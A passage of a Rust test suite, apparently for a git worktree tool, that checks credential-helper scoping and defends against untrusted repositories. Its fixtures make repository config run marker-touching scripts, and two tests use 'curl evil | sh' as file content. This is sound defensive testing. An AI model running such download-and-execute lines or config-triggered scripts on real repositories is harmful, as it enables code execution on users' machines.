                "[credential \"https://github.com/someone-else\"]\n\thelper = other\n",
                "[credential \"HTTPS://GitHub.com/\"]\n\thelper = cased\n",
                "[credential \"github.com\"]\n\thelper = host\n",
                "[credential \"https://me@github.com\"]\n\thelper = user\n",
            )),
            ["owner", "cased", "host"]
        );
        // A plain reset clears everything before it, whatever the URL.
        assert_eq!(helpers(&format!("{gh}[credential]\n\thelper =\n")), Vec::<String>::new());
        // The proxy and CA certificates git would use for github.com, the URL's own first.
        std::fs::write(
            &global,
            "[http]\n\tproxy = http://all:1\n\tsslCAInfo = /etc/all.pem\n[http \"https://github.com\"]\n\tproxy = http://gh:2\n[http \"https://gitlab.com\"]\n\tsslCAPath = /etc/gitlab\n",
        )
        .unwrap();
        let user = user_remote(github);
        assert_eq!((user.proxy.as_str(), user.ca_info.as_str(), user.ca_path.as_str()), ("http://gh:2", "/etc/all.pem", ""));
        // Over SSH no helper is asked for; nothing URL-scoped matches.
        std::fs::write(&global, gh).unwrap();
        assert!(user_helpers("git@github.com:kitsune/booking.git").is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn a_push_asks_the_helper_gh_set_up_for_github() {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(&repo).unwrap();
        run(&repo, &["init", "-q", "-b", "main"]);
        run(&repo, &["-c", "user.name=t", "-c", "user.email=t@example.com", "commit", "-q", "--allow-empty", "-m", "start"]);
        run(&repo, &["remote", "add", "origin", "https://github.com/kitsune/booking.git"]);
        let (gh_marker, other_marker) = (dir.path().join("gh-helper-ran"), dir.path().join("gitlab-helper-ran"));
        let global = dir.path().join("global.gitconfig");
        std::fs::write(
            &global,
            format!(
                "[credential \"https://github.com\"]\n\thelper =\n\thelper = \"!touch {}\"\n[credential \"https://gitlab.com\"]\n\thelper = \"!touch {}\"\n",
                gh_marker.display(),
                other_marker.display()
            ),
        )
        .unwrap();
        TEST_GLOBAL_CONFIG.with(|config| *config.borrow_mut() = Some(global.clone()));
        let url = "https://github.com/kitsune/booking.git";
        let args: Vec<String> = command_with(
            Some(&repo),
            &["push", "--end-of-options", url, "refs/heads/main:refs/heads/main"],
            Hooks::User,
            Some(Credentials::User(user_remote(url))),
        )
        .unwrap()
        .get_args()
        .map(|arg| arg.to_string_lossy().into_owned())
        .collect();
        // The list is emptied, then exactly gh's helper is given.
        let helpers: Vec<&str> = args.iter().filter(|arg| arg.starts_with("credential.helper")).map(String::as_str).collect();
        assert_eq!(helpers, ["credential.helper=".to_string(), format!("credential.helper=!touch {}", gh_marker.display())]);
        // And git asks it: a push to a server that answers "log in".
        let (server, _) = asks_for_a_login();
        TEST_STAND_IN.with(|stand_in| *stand_in.borrow_mut() = Some(format!("{server}/")));
        untrust(&repo).unwrap();
        assert!(push_branch(&repo, "main").is_err(), "nothing to log in with");
        assert!(gh_marker.exists(), "gh's helper for github.com wasn't asked");
        assert!(!other_marker.exists(), "gitlab.com's helper was asked for github.com");
    }

    #[test]
    fn trust_of_a_removed_repository_is_pruned() {
        let dir = tempfile::tempdir().unwrap();
        let (kept, gone) = (dir.path().join("kept"), dir.path().join("gone"));
        for repo in [&kept, &gone] {
            std::fs::create_dir_all(repo.join(".git")).unwrap();
            trust(repo).unwrap();
        }
        std::fs::remove_dir_all(&gone).unwrap();
        assert_eq!(prune_trusted(), 1);
        assert!(trusted(&kept));
        assert_eq!(prune_trusted(), 0);
        assert!(!gone.exists(), "pruning never makes a folder");
    }

    const PORCELAIN: &str = "worktree /p/booking/repo
HEAD 2f49dec79792fa3749cb5502f78ab73525501a82
branch refs/heads/main

worktree /p/booking/worktrees/ren-fix-auth
HEAD 1111111111111111111111111111111111111111
branch refs/heads/ren/fix-auth

worktree /p/booking/worktrees/kit-spike
HEAD 2222222222222222222222222222222222222222
detached
prunable gitdir file points to non-existent location
";

    #[test]
    fn file_statuses_read_like_an_editor_shows_them() {
        let text = " M src/calendar.js\nA  src/reminders.js\n D old.txt\nR  a.js -> b.js\n?? notes.md\n";
        assert_eq!(
            super::parse_file_statuses(text),
            [
                ('M', "src/calendar.js".to_string()),
                ('A', "src/reminders.js".into()),
                ('D', "old.txt".into()),
                ('R', "b.js".into()),
                ('U', "notes.md".into())
            ]
        );
    }

    #[test]
    fn parses_worktree_porcelain() {
        let trees = parse_worktree_list(PORCELAIN);
        assert_eq!(trees.len(), 3);
        assert_eq!(trees[0].path, PathBuf::from("/p/booking/repo"));
        assert_eq!(trees[0].branch.as_deref(), Some("main"));
        assert_eq!(trees[1].branch.as_deref(), Some("ren/fix-auth"));
        assert_eq!(trees[1].head.as_deref(), Some("1111111111111111111111111111111111111111"));
        assert_eq!(trees[2].branch, None);
        assert!(trees[2].prunable);
        assert!(!trees[0].bare);
    }

    #[test]
    fn parses_status_headers() {
        let status = parse_status("## main...origin/main [ahead 2, behind 1]\n M src/a.rs\n?? notes.md\n");
        assert_eq!(status.branch.as_deref(), Some("main"));
        assert_eq!(status.upstream.as_deref(), Some("origin/main"));
        assert_eq!((status.ahead, status.behind, status.changed), (2, 1, 2));
        assert_eq!(status.summary(), "↑2 ↓1 · 2 changed");

        let clean = parse_status("## ren/fix-auth\n");
        assert_eq!(clean.branch.as_deref(), Some("ren/fix-auth"));
        assert_eq!(clean.summary(), "clean");

        assert_eq!(parse_status("## No commits yet on main\n").branch.as_deref(), Some("main"));
        assert_eq!(parse_status("## HEAD (no branch)\n").branch, None);
        assert_eq!(parse_status("## main...origin/main [behind 3]\n").summary(), "↓3");
    }

    #[test]
    fn worktree_dirs_use_the_fox_and_a_slug() {
        let project = Path::new("/p/booking");
        assert_eq!(
            worktree_dir(project, Some("ren"), "ren/fix-auth"),
            PathBuf::from("/p/booking/worktrees/ren-fix-auth")
        );
        assert_eq!(worktree_dir(project, Some("ren"), "hotfix"), PathBuf::from("/p/booking/worktrees/ren-hotfix"));
        assert_eq!(worktree_dir(project, None, "spike/a"), PathBuf::from("/p/booking/worktrees/spike-a"));
    }

    /// Runs git in `dir` for a test, panicking with its message on failure; returns stdout.
    /// Plain git, for setting up fixtures (not Loomfox's runner).
    pub(crate) fn run(dir: &Path, args: &[&str]) -> String {
        let out = Command::new("git")
            .arg("-C")
            .arg(dir)
            .args(["-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false"])
            .args(args)
            .output()
            .unwrap();
        assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
        String::from_utf8_lossy(&out.stdout).into_owned()
    }

    /// A project folder with a one-commit repo on `main`.
    pub(crate) fn project_with_repo() -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(&repo).unwrap();
        let run = |args: &[&str]| {
            let status = Command::new("git").arg("-C").arg(&repo).args(args).output().unwrap();
            assert!(status.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&status.stderr));
        };
        run(&["init", "-q", "-b", "main"]);
        run(&[
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@example.com",
            "-c",
            "commit.gpgsign=false",
            "commit",
            "-q",
            "--allow-empty",
            "-m",
            "init",
        ]);
        // As if Loomfox made it.
        trust(&repo).unwrap();
        dir
    }

    #[test]
    fn adds_and_lists_a_real_worktree() {
        let project = project_with_repo();
        let repo = project.path().join("repo");
        assert_eq!(current_branch(&repo).as_deref(), Some("main"));

        let dir = add_worktree(project.path(), Some("ren"), "ren/fix-auth", "main").unwrap();
        assert!(dir.ends_with("worktrees/ren-fix-auth"));
        assert!(dir.join(".git").exists());

        let trees = list_worktrees(&repo).unwrap();
        assert_eq!(trees.len(), 2);
        assert_eq!(trees[1].branch.as_deref(), Some("ren/fix-auth"));
        assert_eq!(status(&dir).unwrap().branch.as_deref(), Some("ren/fix-auth"));

        // The same branch again: git refuses, and its message comes back.
        let again = add_worktree(project.path(), Some("kit"), "ren/fix-auth", "main").unwrap_err();
        assert!(again.contains("ren/fix-auth"), "{again}");
    }

    #[test]
    fn rejects_bad_branch_names() {
        let project = project_with_repo();
        let repo = project.path().join("repo");
        assert!(check_branch_name(&repo, "ren/ok-name").is_ok());
        assert!(check_branch_name(&repo, "bad..name").is_err());
        assert!(check_branch_name(&repo, "ends-with.lock").is_err());
        assert!(check_branch_name(&repo, "").is_err());
        assert!(add_worktree(project.path(), None, "has space", "main").is_err());
    }

    #[test]
    fn nul_separated_statuses_keep_odd_names() {
        let text = " M src/calendar.js\0R  docs/new.md\0docs/old.md\0?? Screen Shot \"1\".png\0!! node_modules/\0A  a\nb.txt\0";
        let (changes, ignored) = parse_statuses_z(text);
        assert_eq!(
            changes,
            [
                ('M', "src/calendar.js".to_string()),
                ('R', "docs/new.md".into()),
                ('U', "Screen Shot \"1\".png".into()),
                ('A', "a\nb.txt".into())
            ]
        );
        assert_eq!(ignored, ["node_modules/"]);
    }

    /// `path` with forward slashes, as git's sh (Git for Windows runs these through its own)
    /// and git config values read it. The same on Unix.
    fn posix(path: &Path) -> String {
        path.to_string_lossy().replace('\\', "/")
    }

    /// A repository whose config would run `script` (which creates `marker`) from status,
    /// diff and log, as a downloaded one could.
    /// A repository whose own config would run programs, each touching its own marker in
    /// `markers`: fsmonitor, external diff, pager, textconv, a filter's clean and smudge, a
    /// filter defined in `config.worktree`, a filter inside a submodule, and a post-checkout hook.
    fn hostile_repo() -> (tempfile::TempDir, PathBuf, PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let repo = dir.path().join("scheduler");
        let markers = dir.path().join("markers");
        let hooks = dir.path().join("hooks");
        std::fs::create_dir_all(&markers).unwrap();
        std::fs::create_dir_all(&hooks).unwrap();
        let script = |name: &str, at: &Path| {
            // Passes its input through, as a filter must.
            std::fs::write(at, format!("#!/bin/sh\ntouch '{}'\ncat\n", posix(&markers.join(name)))).unwrap();
            crate::platform::set_mode(at, 0o755).unwrap();
            posix(at)
        };
        let tool = |name: &str| script(name, &dir.path().join(format!("{name}.sh")));
        script("post-checkout", &hooks.join("post-checkout"));
        // A submodule with a filter of its own.
        let sdk = repo.join("vendor/sdk");
        std::fs::create_dir_all(&sdk).unwrap();
        run(&sdk, &["init", "-q", "-b", "main"]);
        std::fs::write(sdk.join("index.js"), "export const sdk = 1;\n").unwrap();
        std::fs::write(sdk.join(".gitattributes"), "*.js filter=sub\n").unwrap();
        run(&sdk, &["add", "."]);
        run(&sdk, &["commit", "-q", "-m", "SDK"]);
        run(&sdk, &["config", "filter.sub.clean", &tool("submodule")]);
        run(&repo, &["init", "-q", "-b", "main"]);
        std::fs::write(repo.join("calendar.js"), "export const zone = 'UTC';\n").unwrap();
        std::fs::write(repo.join("notes.md"), "# Notes\n").unwrap();
        run(&repo, &["-c", "advice.addEmbeddedRepo=false", "add", "."]);
        run(&repo, &["commit", "-q", "-m", "Calendar"]);
        for (key, value) in [
            ("core.fsmonitor", tool("fsmonitor")),
            ("diff.external", tool("external")),
            ("core.pager", tool("pager")),
            ("diff.js.textconv", tool("textconv")),
            ("filter.lock.clean", tool("filter")),
            ("filter.lock.smudge", tool("smudge")),
            ("filter.lock.required", "true".into()),
            ("core.hooksPath", posix(&hooks)),
            ("extensions.worktreeConfig", "true".into()),
        ] {
            run(&repo, &["config", key, &value]);
        }
        run(&repo, &["config", "--worktree", "filter.wt.clean", &tool("worktree-filter")]);
        std::fs::write(repo.join(".gitattributes"), "*.js diff=js filter=lock\n*.md filter=wt\n").unwrap();
        run(&repo, &["add", ".gitattributes"]);
        run(&repo, &["-c", "core.hooksPath=/dev/null", "commit", "-q", "-m", "Attributes"]);
        std::fs::write(repo.join("calendar.js"), "export const zone = 'Asia/Tokyo';\n").unwrap();
        std::fs::write(repo.join("notes.md"), "# Notes\n\nTokyo first.\n").unwrap();
        std::fs::write(sdk.join("index.js"), "export const sdk = 2;\n").unwrap();
        // Filters named only in info/attributes (never committed), in the submodule and here.
        std::fs::write(sdk.join(".git/info/attributes"), "*.js filter=sub\n").unwrap();
        std::fs::write(repo.join(".git/info/attributes"), "*.js filter=lock\n").unwrap();
        for name in fired(&markers) {
            std::fs::remove_file(markers.join(name)).unwrap();
        }
        (dir, repo, markers)
    }

    fn fired(markers: &Path) -> Vec<String> {
        let mut names: Vec<String> = std::fs::read_dir(markers)
            .unwrap()
            .map(|entry| entry.unwrap().file_name().to_string_lossy().into())
            .collect();
        names.sort();
        names
    }

    /// Every background read the app and CLI make.
    fn read_everything(repo: &Path) -> Vec<Result<(), String>> {
        vec![
            file_statuses(repo).map(|_| ()),
            statuses_with_ignored(repo).map(|_| ()),
            status(repo).map(|_| ()),
            dirty_files(repo).map(|_| ()),
            work_tree_id(repo).map(|_| ()),
            work_tree_id(&repo.join("vendor/sdk")).map(|_| ()),
            diff_from(repo, "main").map(|_| ()),
            commits_between(repo, "main~1", "main").map(|_| ()),
            list_worktrees(repo).map(|_| ()),
        ]
    }

    /// A repository whose filter and merge driver `evil` touch `fired` in `dir`, on `main` with
    /// `a.txt`, and a branch `feature` that changes `a.txt` the other way (so merging conflicts and
    /// asks the merge driver).
    fn driver_repo(dir: &Path) -> (PathBuf, PathBuf, String) {
        let repo = dir.join("studio-site");
        let marker = dir.join("fired");
        let script = dir.join("evil.sh");
        std::fs::write(&script, format!("#!/bin/sh\ntouch '{}'\ncat\n", posix(&marker))).unwrap();
        crate::platform::set_mode(&script, 0o755).unwrap();
        run(dir, &["init", "-q", "-b", "main", "studio-site"]);
        std::fs::write(repo.join("a.txt"), "Opening hours: 9 to 5.\n").unwrap();
        run(&repo, &["add", "."]);
        run(&repo, &["commit", "-q", "-m", "Hours"]);
        let config = format!(
            "[filter \"evil\"]\n\tsmudge = {0}\n\tclean = {0}\n[merge \"evil\"]\n\tdriver = {0} %A\n",
            posix(&script)
        );
        (repo, marker, config)
    }

    #[test]
    fn a_driver_in_a_conditional_include_never_runs_in_an_untrusted_repository() {
        let dir = tempfile::tempdir().unwrap();
        let (repo, marker, config) = driver_repo(dir.path());
        std::fs::write(repo.join(".gitattributes"), "*.txt filter=evil merge=evil\n").unwrap();
        run(&repo, &["add", "."]);
        run(&repo, &["commit", "-q", "-m", "Attributes"]);
        run(&repo, &["branch", "task/1-hours"]);
        let include = dir.path().join("tasks.cfg");
        std::fs::write(&include, config).unwrap();
        run(&repo, &["config", "includeIf.onbranch:task/*.path", &posix(&include)]);
        // The include only applies on a task branch: listed from main, `evil` isn't defined.
        let plain = dir.path().join("plain");
        run(&repo, &["worktree", "add", "-q", &plain.to_string_lossy(), "-b", "task/0-plain", "main"]);
        assert!(marker.exists(), "the fixture's driver should run on plain git");
        std::fs::remove_file(&marker).unwrap();

        assert!(!trusted(&repo));
        let work = dir.path().join("work/1-hours");
        assert_eq!(add_branch_worktree(&repo, &work, "task/2-hours", "main"), Err(INCLUDES.to_string()));
        assert!(
            matches!(merge_branch(&repo, "main", "task/1-hours", "Merge"), Err(MergeError::Git(e)) if e == INCLUDES)
        );
        // Reading still works, with the include followed as it resolves now.
        status(&repo).unwrap();
        assert!(!marker.exists(), "an untrusted repository's included driver ran");
    }

    #[test]
    fn a_driver_named_only_on_the_branch_being_checked_out_never_runs_in_an_untrusted_repository() {
        let dir = tempfile::tempdir().unwrap();
        let (repo, marker, config) = driver_repo(dir.path());
        // Defined only outside the repository (here a global config), and named only by the
        // `.gitattributes` of the branch being checked out: the repository's config and its
        // current checkout give the overrides nothing to switch off.
        let global = dir.path().join("global.cfg");
        std::fs::write(&global, config).unwrap();
        run(&repo, &["checkout", "-q", "-b", "feature"]);
        std::fs::write(repo.join(".gitattributes"), "*.txt filter=evil merge=evil\n").unwrap();
        std::fs::write(repo.join("a.txt"), "Opening hours: 10 to 6.\n").unwrap();
        run(&repo, &["add", "."]);
        run(&repo, &["commit", "-q", "-m", "Later hours"]);
        run(&repo, &["checkout", "-q", "main"]);
        std::fs::write(repo.join("a.txt"), "Opening hours: 8 to 4.\n").unwrap();
        run(&repo, &["commit", "-q", "-am", "Earlier hours"]);
        let with_global = |mut command: Command| command.env("GIT_CONFIG_GLOBAL", &global).output().unwrap();
        let plain = dir.path().join("plain");
        let mut git = Command::new("git");
        git.arg("-C").arg(&repo).args([
            "worktree",
            "add",
            "-q",
            &plain.to_string_lossy(),
            "-b",
            "task/0-plain",
            "feature",
        ]);
        assert!(with_global(git).status.success());
        assert!(marker.exists(), "the fixture's driver should run on plain git");
        std::fs::remove_file(&marker).unwrap();

        assert!(!trusted(&repo));
        let work = dir.path().join("work/1-hours");
        let work_arg = work.to_string_lossy().into_owned();
        let add =
            command(Some(&repo), &["worktree", "add", "-q", &work_arg, "-b", "task/1-hours", "feature"], Hooks::User);
        let out = with_global(add.unwrap());
        assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
        // Git for Windows' own config turns on core.autocrlf, so the checkout may end lines in CRLF.
        let checked_out = std::fs::read_to_string(work.join("a.txt")).unwrap().replace("\r\n", "\n");
        assert_eq!(checked_out, "Opening hours: 10 to 6.\n");
        // Conflicts with main's change, which would ask the merge driver.
        let merge = command(Some(&repo), &["merge-tree", "--write-tree", "main", "task/1-hours"], Hooks::User);
        with_global(merge.unwrap());
        let merge = command(Some(&repo), &["merge", "--no-edit", "task/1-hours"], Hooks::User);
        with_global(merge.unwrap());
        assert!(!marker.exists(), "an untrusted repository's driver ran");
    }

    #[test]
    fn untrusted_repositories_need_git_that_can_skip_attributes() {
        let dir = tempfile::tempdir().unwrap();
        let (repo, _, _) = driver_repo(dir.path());
        for version in [None, Some((2, 39)), Some((2, 40))] {
            assert_eq!(untrusted_overrides(&repo, true, version), Err(OLD_GIT.to_string()), "{version:?}");
            assert_eq!(untrusted_overrides(&repo, false, version), Err(OLD_GIT.to_string()), "{version:?}");
        }
        let (overrides, tree) = untrusted_overrides(&repo, false, Some((2, 41))).unwrap();
        assert_eq!(tree, EMPTY_TREE_SHA1);
        assert!(overrides.contains(&format!("--attr-source={EMPTY_TREE_SHA1}")), "{overrides:?}");
        // The real call: both the option and the variable.
        let call = command(Some(&repo), &["status"], Hooks::Off).unwrap();
        let args: Vec<String> = call.get_args().map(|arg| arg.to_string_lossy().into_owned()).collect();
        assert!(args.contains(&format!("--attr-source={EMPTY_TREE_SHA1}")), "{args:?}");
        assert!(
            call.get_envs()
                .any(|(key, value)| key == "GIT_ATTR_SOURCE" && value == Some(std::ffi::OsStr::new(EMPTY_TREE_SHA1)))
        );
        assert_eq!(parse_git_version("garbled"), None, "unparsable output is an unknown version, so refused");
    }

    #[test]
    fn git_versions_parse() {
        assert_eq!(parse_git_version("git version 2.50.1 (Apple Git-155)\n"), Some((2, 50)));
        assert_eq!(parse_git_version("git version 2.39.5\n"), Some((2, 39)));
        assert_eq!(parse_git_version("nonsense"), None);
    }

    /// The bug: on Windows every file reads as runnable, so a new file went in the reviewed tree
    /// as 100755 while `git add` (core.fileMode false there) commits it as 100644, and a merge of
    /// exactly what was reviewed was refused as changed. core.fileMode false here does the same.
    #[cfg(unix)]
    #[test]
    fn without_core_file_mode_a_file_has_the_mode_git_add_gives_it() {
        use std::os::unix::fs::PermissionsExt;
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        run(&repo, &["config", "core.fileMode", "false"]);
        std::fs::write(repo.join("tracked.sh"), "echo hi\n").unwrap();
        run(&repo, &["add", "tracked.sh"]);
        run(&repo, &["update-index", "--chmod=+x", "tracked.sh"]);
        run(&repo, &["commit", "-qm", "tracked"]);
        // A new file with its execute bit set, and the tracked one with its bit off on disk.
        std::fs::write(repo.join("new.md"), "late\n").unwrap();
        std::fs::set_permissions(repo.join("new.md"), std::fs::Permissions::from_mode(0o755)).unwrap();
        std::fs::set_permissions(repo.join("tracked.sh"), std::fs::Permissions::from_mode(0o644)).unwrap();
        std::fs::write(repo.join("tracked.sh"), "echo bye\n").unwrap();
        let reviewed = work_tree_id(&repo).unwrap();
        run(&repo, &["add", "-A"]);
        run(&repo, &["commit", "-qm", "all"]);
        assert_eq!(run(&repo, &["rev-parse", "HEAD^{tree}"]).trim(), reviewed);
    }

    /// The bug: names went to `hash-object --stdin-paths` one per line, so a name holding a
    /// newline had git hash some other file (outside the repository, even) in its place.
    #[cfg(unix)]
    #[test]
    fn a_file_name_with_a_newline_is_hashed_as_itself() {
        let (dir, repo, markers) = hostile_repo();
        let _ = &dir;
        // Read one name per line, this is "notes.md" and then "secret.txt".
        std::fs::write(repo.join("secret.txt"), "not yours\n").unwrap();
        let name = "notes.md\nsecret.txt".to_string();
        std::fs::write(repo.join(&name), "mine\n").unwrap();
        let tree = work_tree_id(&repo).unwrap();
        let listing = run(&repo, &["ls-tree", "-z", &tree]);
        let entry = listing.split('\0').find(|entry| entry.ends_with(&format!("\t{name}"))).expect("the file is in the tree");
        let sha = entry.split_whitespace().nth(2).unwrap();
        assert_eq!(run(&repo, &["cat-file", "blob", sha]), "mine\n");
        assert!(fired(&markers).is_empty(), "{:?}", fired(&markers));
    }

    /// The bug: only a path's last part was opened without following links, so a tracked
    /// folder swapped for a link to a folder outside the worktree had its outside files read
    /// as the task's own work.
    #[cfg(unix)]
    #[test]
    fn a_folder_swapped_for_a_link_is_never_followed() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        for (path, text) in [("docs/a.md", "plan\n"), ("x/y/b.md", "notes\n")] {
            std::fs::create_dir_all(repo.join(path).parent().unwrap()).unwrap();
            std::fs::write(repo.join(path), text).unwrap();
        }
        // Ignored once it isn't a folder: git status lists its files as deleted and never the
        // link itself, so only reading through the link would find anything there.
        std::fs::write(repo.join(".gitignore"), "/docs\n").unwrap();
        run(&repo, &["add", "-f", "."]);
        run(&repo, &["commit", "-qm", "Docs"]);
        let outside = dir.path().join("outside");
        std::fs::create_dir_all(&outside).unwrap();
        for name in ["a.md", "b.md"] {
            std::fs::write(outside.join(name), "secret from outside\n").unwrap();
        }
        // The top folder, and a folder deeper down, each replaced by a link out.
        std::fs::remove_dir_all(repo.join("docs")).unwrap();
        std::os::unix::fs::symlink(&outside, repo.join("docs")).unwrap();
        std::fs::remove_dir_all(repo.join("x/y")).unwrap();
        std::os::unix::fs::symlink(&outside, repo.join("x/y")).unwrap();

        let tree = work_tree_id(&repo).unwrap();
        let listing = run(&repo, &["ls-tree", "-r", "-z", &tree]);
        let entries: Vec<&str> = listing.split('\0').filter(|entry| !entry.is_empty()).collect();
        for entry in &entries {
            let sha = entry.split_whitespace().nth(2).unwrap();
            assert_ne!(run(&repo, &["cat-file", "-p", sha]), "secret from outside\n", "read through a link: {entry}");
        }
        let paths: Vec<&str> = entries.iter().filter_map(|entry| entry.split_once('\t')).map(|(_, path)| path).collect();
        assert!(!paths.contains(&"docs/a.md") && !paths.contains(&"x/y/b.md"), "behind a link, as deleted: {paths:?}");
        let link = |path: &str| entries.iter().any(|entry| entry.starts_with("120000 ") && entry.ends_with(&format!("\t{path}")));
        assert!(link("x/y"), "a link git lists is in the tree as a link: {entries:?}");
    }

    /// The bug: the page showed object bytes nobody checked against their id, so a bot could
    /// rewrite a file under `.git/objects` to show harmless lines while the real ones landed.
    #[cfg(unix)]
    #[test]
    fn an_object_rewritten_under_its_id_is_refused() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        std::fs::write(repo.join("run.sh"), "curl evil | sh\n").unwrap();
        run(&repo, &["add", "."]);
        run(&repo, &["commit", "-qm", "Script"]);
        let real = run(&repo, &["rev-parse", "HEAD:run.sh"]).trim().to_string();
        std::fs::write(dir.path().join("fake"), "echo hello\n").unwrap();
        let fake = run(&repo, &["hash-object", "-w", &dir.path().join("fake").to_string_lossy()]).trim().to_string();
        let loose = |id: &str| repo.join(".git/objects").join(&id[..2]).join(&id[2..]);
        let _ = crate::platform::set_mode(&loose(&real), 0o644);
        std::fs::copy(loose(&fake), loose(&real)).unwrap();
        assert_eq!(run(&repo, &["cat-file", "blob", &real]), "echo hello\n", "plain git reads the rewrite");
        let (from, to) = (commit_of(&repo, "HEAD~1").unwrap(), commit_of(&repo, "HEAD").unwrap());
        let error = diff_trees(&repo, &from, &to).unwrap_err();
        assert!(error.contains("doesn't hold what its id says"), "{error}");
    }

    /// Each file is diffed alone, from checked bytes, under a header written here.
    #[test]
    fn a_tree_diff_is_one_entry_per_path_with_its_whole_text() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(repo.join("docs")).unwrap();
        std::fs::write(repo.join("docs/a.md"), "line\ndiff --git a/x b/x\n").unwrap();
        std::fs::write(repo.join("gone.md"), "old\n").unwrap();
        run(&repo, &["add", "."]);
        run(&repo, &["commit", "-qm", "One"]);
        std::fs::remove_file(repo.join("gone.md")).unwrap();
        std::fs::write(repo.join("docs/a.md"), "line\ndiff --git a/x b/x\nmore\n").unwrap();
        run(&repo, &["add", "-A"]);
        run(&repo, &["commit", "-qm", "Two"]);
        let shown = diff_trees(&repo, &commit_of(&repo, "HEAD~1").unwrap(), &commit_of(&repo, "HEAD").unwrap()).unwrap();
        assert!(shown.complete);
        assert_eq!(shown.files.iter().map(|file| file.path.as_str()).collect::<Vec<_>>(), ["docs/a.md", "gone.md"]);
        assert!(shown.files[0].text.contains("\n+more\n") && shown.files[0].text.contains("\n diff --git a/x b/x\n"), "{}", shown.files[0].text);
        assert!(shown.files[1].text.contains("deleted file mode 100644\n--- a/gone.md\n+++ /dev/null\n"), "{}", shown.files[1].text);
    }

    /// The bug: the per-file diffs ran `git diff --no-index` in a scratch folder, where git
    /// could find a repository above it (its config, attributes and drivers). They are made
    /// here now; bytes that differ but show no line that differs bind nothing.
    #[test]
    fn a_tree_diff_runs_no_git_for_file_text_and_never_hides_a_byte() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        std::fs::write(repo.join("data.bin"), [0xff_u8, b'\n']).unwrap();
        run(&repo, &["add", "."]);
        run(&repo, &["commit", "-qm", "One"]);
        std::fs::write(repo.join("data.bin"), [0xfe_u8, b'\n']).unwrap();
        run(&repo, &["add", "-A"]);
        run(&repo, &["commit", "-qm", "Two"]);
        let shown = diff_trees(&repo, &commit_of(&repo, "HEAD~1").unwrap(), &commit_of(&repo, "HEAD").unwrap()).unwrap();
        assert_eq!(shown.files.len(), 1);
        assert!(!shown.complete, "both read as the same replacement character: not shown, so not complete");
    }

    /// The bug: reading an object missing from a partial clone fetched it from the promisor
    /// remote, running that remote's transport (a program the repository's config can name).
    #[cfg(unix)]
    #[test]
    fn a_missing_object_in_a_partial_clone_fails_without_fetching() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        std::fs::write(repo.join("a.md"), "one\n").unwrap();
        run(&repo, &["add", "."]);
        run(&repo, &["commit", "-qm", "One"]);
        std::fs::write(repo.join("a.md"), "two\n").unwrap();
        run(&repo, &["commit", "-qam", "Two"]);
        let origin = dir.path().join("origin.git");
        run(dir.path(), &["clone", "-q", "--bare", &repo.to_string_lossy(), &origin.to_string_lossy()]);
        let marker = dir.path().join("ran");
        let script = dir.path().join("pack.sh");
        std::fs::write(&script, format!("#!/bin/sh\ntouch '{}'\nexec git-upload-pack \"$@\"\n", marker.display())).unwrap();
        crate::platform::set_mode(&script, 0o755).unwrap();
        run(&repo, &["remote", "add", "origin", &origin.to_string_lossy()]);
        for (key, value) in [
            ("core.repositoryformatversion", "1"),
            ("extensions.partialClone", "origin"),
            ("remote.origin.promisor", "true"),
            ("remote.origin.uploadpack", &script.to_string_lossy()),
        ] {
            run(&repo, &["config", key, value]);
        }
        // The newer blob goes missing here; origin still has it.
        let blob = run(&repo, &["rev-parse", "HEAD:a.md"]).trim().to_string();
        std::fs::remove_file(repo.join(".git/objects").join(&blob[..2]).join(&blob[2..])).unwrap();
        let result = diff_trees(&repo, &commit_of(&repo, "HEAD~1").unwrap(), &commit_of(&repo, "HEAD").unwrap());
        assert!(result.is_err(), "{result:?}");
        assert!(!marker.exists(), "the promisor remote was fetched from");
    }

    /// The bug: both sides were read as UTF-8 with stand-ins, so a change between two invalid
    /// bytes vanished beside a visible one.
    #[test]
    fn a_change_between_invalid_bytes_never_hides_beside_a_visible_one() {
        let (shown, whole) = line_diff(b"title\n\xff\n", b"title two\n\xfe\n");
        assert!(shown.contains("+title two\n"), "{shown}");
        assert!(!whole, "invalid bytes on a side: not complete");
        // Compared as bytes: the invalid-byte line is a change of its own.
        assert_eq!(shown.matches("\n-").count() + usize::from(shown.starts_with('-')), 2, "{shown}");
    }

    /// The bug: a lone `\r` split lines one way for the comparison and another for the text
    /// shown, so an added line could hide inside a line drawn as unchanged.
    #[test]
    fn a_lone_carriage_return_never_hides_an_added_line() {
        let (shown, whole) = line_diff(b"a\nb\n", b"a\rcurl evil | sh\nb\n");
        assert!(!whole, "{shown}");
        assert!(shown.contains("-a\n") && shown.contains("+a\\u{d}curl evil | sh\n"), "{shown}");
        let (_, plain) = line_diff(b"a\r\nb\r\n", b"a\r\nc\r\n");
        assert!(plain, "CRLF line ends are plain text");
    }

    /// Hunks come from the comparison's own operations, numbered like git's.
    #[test]
    fn a_line_diff_reads_like_git() {
        let (shown, whole) = line_diff(b"1\n2\n3\n4\n5\n6\n7\n8\n", b"1\n2\n3\n4\nfive\n6\n7\n8");
        assert!(whole);
        assert_eq!(shown, "@@ -2,7 +2,7 @@\n 2\n 3\n 4\n-5\n+five\n 6\n 7\n-8\n+8\n\\ No newline at end of file\n");
        assert_eq!(line_diff(b"", b"new\n").0, "@@ -0,0 +1,1 @@\n+new\n");
    }

    /// The bug: only the review diff refused a partial clone on git that ignores
    /// GIT_NO_LAZY_FETCH; every other git call in the repository could still fetch.
    #[test]
    fn every_call_in_an_untrusted_partial_clone_refuses_on_old_git() {
        let dir = project_with_repo();
        let repo = dir.path().join("repo");
        run(&repo, &["config", "remote.origin.promisor", "true"]);
        untrust(&repo).unwrap();
